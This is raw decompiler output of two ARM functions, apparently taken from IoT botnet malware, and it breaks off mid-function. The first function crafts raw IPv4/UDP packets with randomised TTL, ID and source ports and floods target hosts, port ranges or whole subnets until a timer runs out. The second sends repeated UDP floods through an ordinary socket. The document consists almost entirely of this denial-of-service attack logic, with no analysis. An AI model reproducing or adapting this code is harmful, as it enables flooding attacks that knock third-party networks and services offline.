undefined4 FUN_0001417c(int param_1)

{
  int iVar1;
  byte bVar2;
  undefined1 uVar3;
  char cVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  undefined4 uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int iVar16;
  uint extraout_r2;
  uint uVar17;
  uint uVar18;
  int iVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  undefined1 *puVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  undefined1 *puVar27;
  char *pcVar28;
  uint uVar29;
  uint uVar30;
  undefined4 *puVar31;
  bool bVar32;
  longlong lVar33;
  undefined8 uVar34;
  int local_6c0;
  uint local_6b0;
  uint local_6a8;
  undefined4 local_684;
  undefined2 local_680;
  undefined2 local_67e;
  undefined4 local_67c;
  undefined4 local_678;
  undefined4 local_674;
  char local_670 [2];
  undefined2 local_66e;
  undefined2 local_66c;
  undefined2 local_66a;
  char local_668;
  undefined1 local_667;
  undefined2 local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined2 local_65c;
  undefined2 local_65a;
  undefined2 local_658;
  undefined2 local_656;
  undefined1 auStack_654 [1576];
  
  if ((param_1 != 0) && (iVar5 = FUN_00048d70(2,3,0x11), -1 < iVar5)) {
    local_684 = 1;
    iVar6 = FUN_00048c60(iVar5,0,3,&local_684,4);
    if (-1 < iVar6) {
      uVar17 = (uint)*(ushort *)(param_1 + 0x18);
      if ((uVar17 == 0) && (uVar17 = (uint)*(ushort *)(param_1 + 0x16), uVar17 == 0)) {
        uVar17 = 0x30;
        local_6a8 = 0x30;
      }
      else {
        local_6a8 = uVar17;
        if (uVar17 < 0x1c) {
          local_6a8 = 0x1c;
        }
      }
      local_674 = 0;
      if (*(ushort *)(param_1 + 0x1a) != 0) {
        uVar17 = (uint)*(ushort *)(param_1 + 0x1a);
      }
      local_678 = 0;
      if (uVar17 < local_6a8) {
        uVar17 = local_6a8;
      }
      uVar18 = DAT_00015204;
      if ((int)uVar17 < (int)DAT_00015204) {
        uVar18 = uVar17;
      }
      local_67e = *(undefined2 *)(param_1 + 2);
      local_67c = *(undefined4 *)(param_1 + 4);
      local_680 = 2;
      local_670[0] = 'E';
      bVar2 = FUN_00048e30();
      local_656 = 0;
      local_670[1] = (bVar2 & 1) << 3;
      local_660 = *(undefined4 *)(param_1 + 4);
      local_65a = *(undefined2 *)(param_1 + 2);
      local_667 = 0x11;
      lVar33 = FUN_0004d7e4(0);
      iVar16 = *(int *)(param_1 + 0x10f8);
      uVar30 = *(uint *)(param_1 + 0x1100);
      lVar33 = lVar33 + (ulonglong)*(uint *)(param_1 + 0x10);
      uVar17 = (uint)lVar33;
      iVar19 = (int)((ulonglong)lVar33 >> 0x20);
      uVar20 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
      iVar6 = iVar16;
      if (iVar16 < 1) {
        iVar6 = 1;
      }
      uVar7 = FUN_00048128(*(undefined2 *)(param_1 + 2));
      iVar1 = DAT_00015208;
      uVar21 = *(uint *)(param_1 + 0x10fc);
      if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar7) {
        uVar21 = uVar7;
      }
      uVar22 = uVar30 & ~((int)uVar30 >> 0x1f);
      if (*(char *)(param_1 + 0x28) == '\0') {
        if (*(char *)(param_1 + 0x14) != '\0') {
          puVar23 = (undefined1 *)(DAT_00015208 + 0x14903);
          do {
            uVar34 = FUN_0004d7e4(0);
            iVar10 = (int)((ulonglong)uVar34 >> 0x20);
            bVar32 = (uint)uVar34 < uVar17;
            if ((int)(iVar10 - (iVar19 + (uint)bVar32)) < 0 ==
                (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar32))) break;
            uVar12 = uVar18;
            if (uVar18 != local_6a8) {
              uVar8 = FUN_00048e30();
              FUN_00042624(uVar8,(1 - local_6a8) + uVar18);
              uVar12 = extraout_r1 + local_6a8;
            }
            uVar26 = DAT_00015204;
            uVar24 = *(uint *)(param_1 + 0x102c);
            if ((int)uVar24 < 1) {
              if ((int)DAT_00015204 <= (int)uVar12) {
                uVar12 = DAT_00015204;
              }
              if (*(int *)(DAT_0001520c + 0x14394) == 0) {
                puVar27 = (undefined1 *)(iVar1 + 0x14327);
                do {
                  uVar3 = FUN_00048e30();
                  puVar27 = puVar27 + 1;
                  *puVar27 = uVar3;
                } while (puVar23 != puVar27);
                *(undefined4 *)(DAT_00015210 + 0x143d8) = 1;
              }
              FUN_0004a5cc(auStack_654,DAT_00015214 + 0x143e8,uVar12);
            }
            else {
              if ((int)DAT_00015204 <= (int)uVar24) {
                uVar24 = DAT_00015204;
              }
              FUN_0004a5cc(auStack_654,param_1 + 0x29,uVar24);
              uVar12 = uVar24;
              if ((*(int *)(param_1 + 0x1c) != 0) &&
                 (uVar9 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar24 < (int)uVar9)) {
                uVar12 = uVar26;
                if ((int)uVar9 < (int)uVar26) {
                  uVar12 = uVar9;
                }
                if (*(int *)(param_1 + 0x10b4) == 0) {
                  if ((int)uVar24 < (int)uVar12) {
                    pcVar28 = local_670 + uVar24 + 0x1b;
                    iVar10 = 0;
                    do {
                      FUN_00042624(iVar10,uVar24);
                      iVar10 = iVar10 + 1;
                      pcVar28 = pcVar28 + 1;
                      *pcVar28 = *(char *)(param_1 + 0x29 + extraout_r1_02);
                    } while (uVar12 - uVar24 != iVar10);
                  }
                }
                else if ((int)uVar24 < (int)uVar12) {
                  pcVar28 = local_670 + uVar24 + 0x1b;
                  do {
                    cVar4 = FUN_00048e30();
                    pcVar28 = pcVar28 + 1;
                    *pcVar28 = cVar4;
                  } while (auStack_654 + (uVar12 - 1) != pcVar28);
                }
              }
            }
            uVar26 = uVar12 + 0x1c & 0xffff;
            local_66e = FUN_00046a70(uVar26);
            uVar9 = FUN_00048e30();
            uVar24 = uVar9 & DAT_00015218;
            if ((int)uVar9 < 1) {
              uVar24 = -(-uVar9 & DAT_00015218);
            }
            local_66c = FUN_00046a70(uVar24 - 0x4ccc & 0xffff);
            local_66a = 0;
            uVar24 = FUN_00048e30();
            if ((uVar24 & 1) == 0) {
              iVar10 = FUN_00048e30();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x80;
            }
            else {
              iVar10 = FUN_00048e30();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x40;
            }
            local_658 = FUN_00046a70(uVar26 - 0x14 & 0xffff);
            local_6c0 = 0;
            do {
              uVar26 = uVar7;
              if (iVar16 < 2) {
                uVar8 = *(undefined4 *)(param_1 + 4);
              }
              else {
                uVar8 = *(undefined4 *)(param_1 + 0x10b8 + local_6c0 * 4);
              }
              do {
                local_67c = uVar8;
                local_660 = uVar8;
                local_65a = FUN_00046a70(uVar26 & 0xffff);
                local_67e = FUN_00046a70(uVar26 & 0xffff);
                local_664 = FUN_000307cc(param_1 + 0x1108);
                uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar24 == 0) {
                  uVar24 = FUN_00048e30();
                  if ((uVar24 & 1) == 0) {
                    iVar10 = FUN_00048e30();
                    uVar24 = (iVar10 - (((int)((ulonglong)
                                               ((longlong)iVar10 * (longlong)DAT_00015230) >> 0x20)
                                         + iVar10 >> 0xf) - (iVar10 >> 0x1f)) * DAT_00015234) +
                             10000U & 0xffff;
                  }
                  else {
                    uVar9 = FUN_00048e30();
                    uVar24 = uVar9 & 0x3ff;
                    if ((int)uVar9 < 1) {
                      uVar24 = -(uVar9 * -0x400000 >> 0x16);
                    }
                    uVar24 = uVar24 + 0x400 & 0xffff;
                  }
                }
                local_65c = FUN_00046a70(uVar24);
                local_666 = FUN_0001b12c(local_670,0x14);
                local_656 = FUN_0001b19c(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                uVar11 = FUN_00048c28(iVar5,local_670,uVar12 + 0x1c,0x4000,&local_680,0x10);
                if (0 < (int)uVar30) {
                  uVar24 = uVar22;
                  if ((int)uVar22 < (int)uVar20) {
                    uVar11 = FUN_00048e30(uVar11);
                    FUN_00042624(uVar11,(uVar20 + 1) - uVar22);
                    uVar24 = extraout_r1_00 + uVar22;
                  }
                  FUN_0004db14(uVar24);
                }
                uVar26 = uVar26 + 1;
              } while ((int)uVar26 <= (int)uVar21);
              local_6c0 = local_6c0 + 1;
            } while (iVar6 != local_6c0);
          } while (*(char *)(param_1 + 0x14) != '\0');
        }
      }
      else {
        uVar12 = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
        iVar1 = DAT_0001521c;
        cVar4 = *(char *)(param_1 + 0x28);
        uVar24 = extraout_r2;
        uVar26 = uVar12;
        if (cVar4 != ' ') {
          uVar24 = -1 << (uint)(byte)(0x20 - cVar4);
          uVar26 = uVar12 & uVar24;
          uVar24 = ~uVar24 | uVar12;
          uVar12 = local_6b0;
        }
        local_6b0 = uVar12;
        if (cVar4 != ' ') {
          local_6b0 = uVar24;
        }
        if (*(char *)(param_1 + 0x14) != '\0') {
          puVar23 = (undefined1 *)(DAT_0001521c + 0x14d6f);
          do {
            uVar34 = FUN_0004d7e4(0);
            iVar10 = (int)((ulonglong)uVar34 >> 0x20);
            bVar32 = (uint)uVar34 < uVar17;
            if ((int)(iVar10 - (iVar19 + (uint)bVar32)) < 0 ==
                (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar32))) break;
            uVar12 = uVar18;
            if (uVar18 != local_6a8) {
              uVar8 = FUN_00048e30();
              FUN_00042624(uVar8,(1 - local_6a8) + uVar18);
              uVar12 = extraout_r1_01 + local_6a8;
            }
            uVar24 = DAT_00015204;
            uVar9 = *(uint *)(param_1 + 0x102c);
            if ((int)uVar9 < 1) {
              if ((int)DAT_00015204 <= (int)uVar12) {
                uVar12 = DAT_00015204;
              }
              if (*(int *)(DAT_00015220 + 0x1480c) == 0) {
                puVar27 = (undefined1 *)(iVar1 + 0x14793);
                do {
                  uVar3 = FUN_00048e30();
                  puVar27 = puVar27 + 1;
                  *puVar27 = uVar3;
                } while (puVar23 != puVar27);
                *(undefined4 *)(DAT_00015224 + 0x14850) = 1;
              }
              FUN_0004a5cc(auStack_654,DAT_00015228 + 0x14860,uVar12);
            }
            else {
              if ((int)DAT_00015204 <= (int)uVar9) {
                uVar9 = DAT_00015204;
              }
              FUN_0004a5cc(auStack_654,param_1 + 0x29,uVar9);
              uVar12 = uVar9;
              if ((*(int *)(param_1 + 0x1c) != 0) &&
                 (uVar29 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar9 < (int)uVar29)) {
                uVar12 = uVar29;
                if ((int)uVar24 <= (int)uVar29) {
                  uVar12 = uVar24;
                }
                if (*(int *)(param_1 + 0x10b4) == 0) {
                  if ((int)uVar9 < (int)uVar12) {
                    pcVar28 = local_670 + uVar9 + 0x1b;
                    iVar10 = 0;
                    do {
                      FUN_00042624(iVar10,uVar9);
                      iVar10 = iVar10 + 1;
                      pcVar28 = pcVar28 + 1;
                      *pcVar28 = *(char *)(param_1 + 0x29 + extraout_r1_03);
                    } while (uVar12 - uVar9 != iVar10);
                  }
                }
                else if ((int)uVar9 < (int)uVar12) {
                  pcVar28 = local_670 + uVar9 + 0x1b;
                  do {
                    cVar4 = FUN_00048e30();
                    pcVar28 = pcVar28 + 1;
                    *pcVar28 = cVar4;
                  } while (auStack_654 + (uVar12 - 1) != pcVar28);
                }
              }
            }
            uVar29 = uVar12 + 0x1c;
            local_66e = FUN_00046a70(uVar29 & 0xffff);
            uVar9 = FUN_00048e30();
            uVar24 = uVar9 & DAT_00015218;
            if ((int)uVar9 < 1) {
              uVar24 = -(-uVar9 & DAT_00015218);
            }
            local_66c = FUN_00046a70(uVar24 - 0x4ccc & 0xffff);
            local_66a = 0;
            uVar24 = FUN_00048e30();
            if ((uVar24 & 1) == 0) {
              iVar10 = FUN_00048e30();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x80;
            }
            else {
              iVar10 = FUN_00048e30();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x40;
            }
            local_658 = FUN_00046a70((uVar29 & 0xffff) - 0x14 & 0xffff);
            uVar24 = DAT_0001522c;
            if (*(char *)(param_1 + 0x28) == ' ') {
              local_67c = FUN_00046a4c(uVar26);
              local_660 = local_67c;
              local_664 = FUN_000307cc(param_1 + 0x1108);
              uVar24 = (uint)*(ushort *)(param_1 + 0x20);
              if (uVar24 == 0) {
                uVar24 = FUN_00048e30();
                if ((uVar24 & 1) == 0) {
                  iVar10 = FUN_00048e30();
                  uVar24 = (iVar10 - DAT_00015234 *
                                     (((int)((ulonglong)((longlong)iVar10 * (longlong)DAT_00015230)
                                            >> 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f))) + 10000U
                           & 0xffff;
                }
                else {
                  uVar9 = FUN_00048e30();
                  uVar24 = uVar9 & DAT_0001522c;
                  if ((int)uVar9 < 1) {
                    uVar24 = -(-uVar9 & DAT_0001522c);
                  }
                  uVar24 = uVar24 + 0x400 & 0xffff;
                }
              }
              local_65c = FUN_00046a70(uVar24);
              local_666 = FUN_0001b12c(local_670,0x14);
              local_656 = FUN_0001b19c(&local_65c,uVar12 + 8,local_664,local_660,0x11);
              uVar8 = FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
              if (1 < iVar16) {
                puVar31 = (undefined4 *)(param_1 + 0x10bc);
                local_6c0 = 1;
                uVar24 = uVar7;
                do {
                  do {
                    local_67c = *puVar31;
                    local_660 = local_67c;
                    local_65a = FUN_00046a70(uVar24 & 0xffff);
                    local_67e = FUN_00046a70(uVar24 & 0xffff);
                    local_664 = FUN_000307cc(param_1 + 0x1108);
                    uVar9 = (uint)*(ushort *)(param_1 + 0x20);
                    if (uVar9 == 0) {
                      uVar9 = FUN_00048e30();
                      if ((uVar9 & 1) == 0) {
                        iVar10 = FUN_00048e30();
                        uVar9 = (iVar10 - (((int)((ulonglong)
                                                  ((longlong)iVar10 * (longlong)DAT_00015230) >>
                                                 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                          DAT_00015234) + 10000U & 0xffff;
                      }
                      else {
                        uVar13 = FUN_00048e30();
                        uVar9 = uVar13 & 0x3ff;
                        if ((int)uVar13 < 1) {
                          uVar9 = -(uVar13 * -0x400000 >> 0x16);
                        }
                        uVar9 = uVar9 + 0x400 & 0xffff;
                      }
                    }
                    local_65c = FUN_00046a70(uVar9);
                    uVar24 = uVar24 + 1;
                    local_666 = FUN_0001b12c(local_670,0x14);
                    local_656 = FUN_0001b19c(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                    uVar8 = FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                  } while ((int)uVar24 <= (int)uVar21);
                  local_6c0 = local_6c0 + 1;
                  puVar31 = puVar31 + 1;
                  uVar24 = uVar7;
                } while (local_6c0 < iVar6);
              }
LAB_00014e9c:
              if (0 < (int)uVar30) {
                uVar12 = uVar22;
                if ((int)uVar22 < (int)uVar20) {
                  uVar8 = FUN_00048e30(uVar8);
                  FUN_00042624(uVar8,(uVar20 + 1) - uVar22);
                  uVar12 = extraout_r1_04 + uVar22;
                }
                FUN_0004db14(uVar12);
              }
            }
            else {
              if (*(char *)(param_1 + 0x28) == '\x1f') {
                local_67c = FUN_00046a4c(uVar26);
                iVar10 = param_1 + 0x1108;
                local_660 = local_67c;
                local_664 = FUN_000307cc(iVar10);
                uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar24 == 0) {
                  uVar24 = FUN_00048e30();
                  if ((uVar24 & 1) == 0) {
                    iVar25 = FUN_00048e30();
                    uVar24 = (iVar25 - DAT_00015234 *
                                       (((int)((ulonglong)
                                               ((longlong)iVar25 * (longlong)DAT_00015230) >> 0x20)
                                         + iVar25 >> 0xf) - (iVar25 >> 0x1f))) + 10000U & 0xffff;
                  }
                  else {
                    uVar9 = FUN_00048e30();
                    uVar24 = uVar9 & DAT_0001522c;
                    if ((int)uVar9 < 1) {
                      uVar24 = -(-uVar9 & DAT_0001522c);
                    }
                    uVar24 = uVar24 + 0x400 & 0xffff;
                  }
                }
                FUN_00046a70(uVar24);
                FUN_0001b12c(local_670,0x14);
                iVar25 = uVar12 + 8;
                local_656 = FUN_0001b19c(&local_65c,iVar25,local_664,local_660,0x11);
                FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                local_67c = FUN_00046a4c(local_6b0);
                local_660 = local_67c;
                local_664 = FUN_000307cc(iVar10);
                uVar12 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar12 == 0) {
                  uVar12 = FUN_00048e30();
                  if ((uVar12 & 1) == 0) {
                    iVar15 = FUN_00048e30();
                    uVar12 = (iVar15 - DAT_00015234 *
                                       (((int)((ulonglong)
                                               ((longlong)iVar15 * (longlong)DAT_00015230) >> 0x20)
                                         + iVar15 >> 0xf) - (iVar15 >> 0x1f))) + 10000U & 0xffff;
                  }
                  else {
                    uVar24 = FUN_00048e30();
                    uVar12 = uVar24 & DAT_0001522c;
                    if ((int)uVar24 < 1) {
                      uVar12 = -(-uVar24 & DAT_0001522c);
                    }
                    uVar12 = uVar12 + 0x400 & 0xffff;
                  }
                }
                local_65c = FUN_00046a70(uVar12);
                local_666 = FUN_0001b12c(local_670,0x14);
                local_656 = FUN_0001b19c(&local_65c,iVar25,local_664,local_660,0x11);
                uVar8 = FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                if (1 < iVar16) {
                  puVar31 = (undefined4 *)(param_1 + 0x10bc);
                  local_6c0 = 1;
                  uVar12 = uVar7;
                  do {
                    do {
                      local_67c = *puVar31;
                      local_660 = local_67c;
                      local_65a = FUN_00046a70(uVar12 & 0xffff);
                      local_67e = FUN_00046a70(uVar12 & 0xffff);
                      local_664 = FUN_000307cc(iVar10);
                      uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                      if (uVar24 == 0) {
                        uVar24 = FUN_00048e30();
                        if ((uVar24 & 1) == 0) {
                          iVar15 = FUN_00048e30();
                          uVar24 = (iVar15 - (((int)((ulonglong)
                                                     ((longlong)iVar15 * (longlong)DAT_00015230) >>
                                                    0x20) + iVar15 >> 0xf) - (iVar15 >> 0x1f)) *
                                             DAT_00015234) + 10000U & 0xffff;
                        }
                        else {
                          uVar9 = FUN_00048e30();
                          uVar24 = uVar9 & 0x3ff;
                          if ((int)uVar9 < 1) {
                            uVar24 = -(uVar9 * -0x400000 >> 0x16);
                          }
                          uVar24 = uVar24 + 0x400 & 0xffff;
                        }
                      }
                      local_65c = FUN_00046a70(uVar24);
                      uVar12 = uVar12 + 1;
                      local_666 = FUN_0001b12c(local_670,0x14);
                      local_656 = FUN_0001b19c(&local_65c,iVar25,local_664,local_660,0x11);
                      uVar8 = FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                    } while ((int)uVar12 <= (int)uVar21);
                    local_6c0 = local_6c0 + 1;
                    puVar31 = puVar31 + 1;
                    uVar12 = uVar7;
                  } while (local_6c0 < iVar6);
                }
                goto LAB_00014e9c;
              }
              if (uVar26 + 1 < local_6b0) {
                uVar9 = uVar26 + 1;
                do {
                  local_67c = FUN_00046a4c(uVar9);
                  local_660 = local_67c;
                  local_664 = FUN_000307cc(param_1 + 0x1108);
                  uVar13 = (uint)*(ushort *)(param_1 + 0x20);
                  if (uVar13 == 0) {
                    uVar13 = FUN_00048e30();
                    if ((uVar13 & 1) == 0) {
                      iVar10 = FUN_00048e30();
                      uVar13 = (iVar10 - (((int)((ulonglong)
                                                 ((longlong)iVar10 * (longlong)DAT_00015230) >> 0x20
                                                ) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                         DAT_00015234) + 10000U & 0xffff;
                    }
                    else {
                      uVar14 = FUN_00048e30();
                      uVar13 = uVar14 & uVar24;
                      if ((int)uVar14 < 1) {
                        uVar13 = -(-uVar14 & uVar24);
                      }
                      uVar13 = uVar13 + 0x400 & 0xffff;
                    }
                  }
                  local_65c = FUN_00046a70(uVar13);
                  uVar9 = uVar9 + 1;
                  local_666 = FUN_0001b12c(local_670,0x14);
                  local_656 = FUN_0001b19c(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                  FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                } while (uVar9 < local_6b0);
              }
              if (1 < iVar16) {
                puVar31 = (undefined4 *)(param_1 + 0x10bc);
                local_6c0 = 1;
                uVar24 = uVar7;
                do {
                  do {
                    local_67c = *puVar31;
                    local_660 = local_67c;
                    local_65a = FUN_00046a70(uVar24 & 0xffff);
                    local_67e = FUN_00046a70(uVar24 & 0xffff);
                    local_664 = FUN_000307cc(param_1 + 0x1108);
                    uVar9 = (uint)*(ushort *)(param_1 + 0x20);
                    if (uVar9 == 0) {
                      uVar9 = FUN_00048e30();
                      if ((uVar9 & 1) == 0) {
                        iVar10 = FUN_00048e30();
                        uVar9 = (iVar10 - (((int)((ulonglong)
                                                  ((longlong)iVar10 * (longlong)DAT_00015230) >>
                                                 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                          DAT_00015234) + 10000U & 0xffff;
                      }
                      else {
                        uVar13 = FUN_00048e30();
                        uVar9 = uVar13 & 0x3ff;
                        if ((int)uVar13 < 1) {
                          uVar9 = -(uVar13 * -0x400000 >> 0x16);
                        }
                        uVar9 = uVar9 + 0x400 & 0xffff;
                      }
                    }
                    local_65c = FUN_00046a70(uVar9);
                    uVar24 = uVar24 + 1;
                    local_666 = FUN_0001b12c(local_670,0x14);
                    local_656 = FUN_0001b19c(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                    FUN_00048c28(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                  } while ((int)uVar24 <= (int)uVar21);
                  local_6c0 = local_6c0 + 1;
                  puVar31 = puVar31 + 1;
                  uVar24 = uVar7;
                } while (local_6c0 < iVar6);
              }
            }
          } while (*(char *)(param_1 + 0x14) != '\0');
        }
      }
    }
    FUN_0004d814(iVar5);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001532c @ 0001532c
// ---------------------------------------------------------

undefined4 FUN_0001532c(undefined4 *param_1)

{
  char cVar1;
  int iVar2;
  undefined1 uVar3;
  undefined2 uVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  int *piVar8;
  undefined4 uVar9;
  uint uVar10;
  int iVar11;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  uint uVar12;
  uint extraout_r2;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  undefined1 *puVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  undefined1 *puVar26;
  uint uVar27;
  uint uVar28;
  int iVar29;
  undefined4 *puVar30;
  bool bVar31;
  longlong lVar32;
  undefined8 uVar33;
  undefined1 *local_c68;
  uint local_c58;
  undefined4 local_c14;
  undefined4 local_c10;
  undefined4 local_c0c;
  undefined4 local_c08;
  undefined4 uStack_c04;
  undefined4 local_c00;
  undefined1 auStack_bfc [15];
  undefined1 auStack_bed [1501];
  int local_610;
  int local_60c;
  undefined4 local_608;
  undefined4 uStack_604;
  
  if (param_1 != (undefined4 *)0x0) {
    uVar12 = (uint)*(ushort *)(param_1 + 6);
    if (uVar12 == 0) {
      uVar12 = 1;
    }
    uVar15 = uVar12;
    if (*(ushort *)((int)param_1 + 0x1a) != 0) {
      uVar15 = (uint)*(ushort *)((int)param_1 + 0x1a);
    }
    iVar5 = FUN_00048d70(2,2,0x11);
    if (-1 < iVar5) {
      local_c14 = 0;
      FUN_00048c60(iVar5,0,10,&local_c14,4);
      iVar13 = param_1[0x4f4];
      if (iVar13 != 0) {
        local_60c = iVar13 >> 0x1f;
        local_608 = 0;
        uStack_604 = 0;
        local_610 = iVar13;
        FUN_00048c60(iVar5,1,0x42,&local_610,0x10);
      }
      uVar14 = DAT_00015ed4;
      if ((int)uVar15 < (int)DAT_00015ed4) {
        uVar14 = uVar15;
      }
      uVar15 = uVar14;
      if ((int)uVar14 <= (int)uVar12) {
        uVar15 = uVar12;
      }
      lVar32 = FUN_0004d7e4(0);
      uVar28 = param_1[0x440];
      uVar16 = (uint)(lVar32 + (ulonglong)(uint)param_1[4]);
      iVar17 = (int)(lVar32 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar11 = param_1[0x43e];
      uVar18 = param_1[0x441] & ~((int)param_1[0x441] >> 0x1f);
      iVar13 = iVar11;
      if (iVar11 < 1) {
        iVar13 = 1;
      }
      uVar6 = FUN_00048128(*(undefined2 *)((int)param_1 + 2));
      iVar2 = DAT_00015ed8;
      uVar19 = param_1[0x43f];
      if ((int)param_1[0x43f] <= (int)uVar6) {
        uVar19 = uVar6;
      }
      uVar20 = uVar28 & ~((int)uVar28 >> 0x1f);
      if (*(char *)(param_1 + 10) == '\0') {
        puVar21 = (undefined1 *)(DAT_00015ed8 + 0x15a3f);
        while( true ) {
          uVar33 = FUN_0004d7e4(0);
          iVar29 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar16;
          if (((int)(iVar29 - (iVar17 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar29,iVar17) != SBORROW4(iVar29 - iVar17,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) break;
          uVar10 = uVar12;
          if ((int)uVar12 < (int)uVar14) {
            uVar7 = FUN_00048e30();
            FUN_00042624(uVar7,(1 - uVar12) + uVar15);
            uVar10 = extraout_r1 + uVar12;
          }
          uVar24 = DAT_00015ed4;
          uVar22 = param_1[0x40b];
          if ((int)uVar22 < 1) {
            if ((int)DAT_00015ed4 <= (int)uVar10) {
              uVar10 = DAT_00015ed4;
            }
            if (*(int *)(DAT_00015edc + 0x154ec) == 0) {
              puVar26 = (undefined1 *)(iVar2 + 0x15463);
              do {
                uVar3 = FUN_00048e30();
                puVar26 = puVar26 + 1;
                *puVar26 = uVar3;
              } while (puVar26 != puVar21);
              *(undefined4 *)(DAT_00015ee0 + 0x1552c) = 1;
            }
            FUN_0004a5cc(auStack_bed + 1,DAT_00015ee4 + 0x15540,uVar10);
          }
          else {
            if ((int)DAT_00015ed4 <= (int)uVar22) {
              uVar22 = DAT_00015ed4;
            }
            local_c68 = auStack_bed + 1;
            FUN_0004a5cc(local_c68,(int)param_1 + 0x29,uVar22);
            uVar10 = uVar22;
            if ((param_1[7] != 0) &&
               (uVar23 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar23)) {
              uVar10 = uVar24;
              if ((int)uVar23 < (int)uVar24) {
                uVar10 = uVar23;
              }
              if (param_1[0x42d] == 0) {
                if ((int)uVar22 < (int)uVar10) {
                  local_c68 = local_c68 + (uVar22 - 1);
                  iVar29 = 0;
                  do {
                    FUN_00042624(iVar29,uVar22);
                    iVar29 = iVar29 + 1;
                    local_c68 = local_c68 + 1;
                    *local_c68 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_04);
                  } while (iVar29 != uVar10 - uVar22);
                }
              }
              else if ((int)uVar22 < (int)uVar10) {
                local_c68 = local_c68 + (uVar22 - 1);
                do {
                  uVar3 = FUN_00048e30();
                  local_c68 = local_c68 + 1;
                  *local_c68 = uVar3;
                } while (local_c68 != auStack_bed + uVar10);
              }
            }
          }
          uVar24 = DAT_00015ed4;
          local_c58 = 0;
          do {
            uVar22 = uVar6;
            if (iVar11 < 2) {
              uVar7 = param_1[1];
            }
            else {
              uVar7 = param_1[local_c58 + 0x42e];
            }
            do {
              local_c0c = *param_1;
              uStack_c04 = param_1[2];
              local_c00 = param_1[3];
              local_c08 = uVar7;
              uVar4 = FUN_00046a70(uVar22 & 0xffff);
              local_c0c = CONCAT22(uVar4,(undefined2)local_c0c);
              piVar8 = (int *)FUN_00048c28(iVar5,auStack_bed + 1,uVar10,0x4000,&local_c0c,0x10);
              if (param_1[0x4f4] != 0) {
                local_c10 = 0x10;
                do {
                  piVar8 = (int *)FUN_00048158(iVar5,&local_610,uVar24,0,auStack_bfc,&local_c10);
                  if (-1 < (int)piVar8) break;
                  piVar8 = (int *)FUN_00043ca4();
                } while (*piVar8 == 4);
              }
              if (0 < (int)uVar28) {
                uVar23 = uVar20;
                if ((int)uVar20 < (int)uVar18) {
                  uVar9 = FUN_00048e30(piVar8);
                  FUN_00042624(uVar9,(uVar18 + 1) - uVar20);
                  uVar23 = extraout_r1_00 + uVar20;
                }
                FUN_0004db14(uVar23);
              }
              uVar22 = uVar22 + 1;
            } while ((int)uVar22 <= (int)uVar19);
            local_c58 = local_c58 + 1;
          } while (iVar13 != local_c58);
        }
      }
      else {
        uVar10 = FUN_00048104(param_1[9]);
        iVar2 = DAT_00015ee8;
        cVar1 = *(char *)(param_1 + 10);
        uVar22 = extraout_r2;
        uVar24 = uVar10;
        if (cVar1 != ' ') {
          uVar24 = -1 << (uint)(byte)(0x20 - cVar1);
          uVar22 = ~uVar24 | uVar10;
